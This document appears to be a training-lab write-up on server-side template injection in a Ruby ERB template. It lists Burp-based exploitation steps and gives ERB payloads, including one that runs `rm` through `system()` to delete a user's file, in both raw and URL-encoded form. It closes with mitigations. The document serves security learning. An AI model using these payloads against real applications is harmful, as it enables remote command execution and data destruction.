# Server-Side Template Injection - Basic ERB

## Vulnerability Name

Server-side template injection in an ERB template.

## Description

The application rendered the `message` parameter inside an ERB template without safely separating user input from template code. ERB execution tags allowed operating-system command execution, which was used to delete Carlos's `morale.txt` file.

## Exploitation Steps

1. Opened the lab in Burp's browser and captured the `message` request in Burp Proxy.
2. Sent the request to Burp Repeater and tested ERB expression rendering with `<%= 7*7 %>`.
3. Switched to an ERB execution tag for command execution.
4. Ran `rm /home/carlos/morale.txt` through Ruby `system()`.
5. Confirmed the lab banner changed to `Solved`.

## Payloads Used

Test payload:

```erb
<%= 7*7 %>
```

Final payload:

```erb
<% system("rm /home/carlos/morale.txt") %>
```

URL parameter:

```text
/?message=%3C%25%20system(%22rm%20%2Fhome%2Fcarlos%2Fmorale.txt%22)%20%25%3E
```

## Mitigation Techniques

1. Do not build templates from user-controlled strings.
2. Render user input only as escaped data, not template source.
3. Use sandboxed template contexts with a strict allowlist.
4. Remove dangerous runtime helpers from templates.
5. Run the application with least-privilege OS permissions.

## Key Learnings

Expression rendering is enough to confirm SSTI, but exploitability depends on the template engine's execution features and exposed runtime methods.
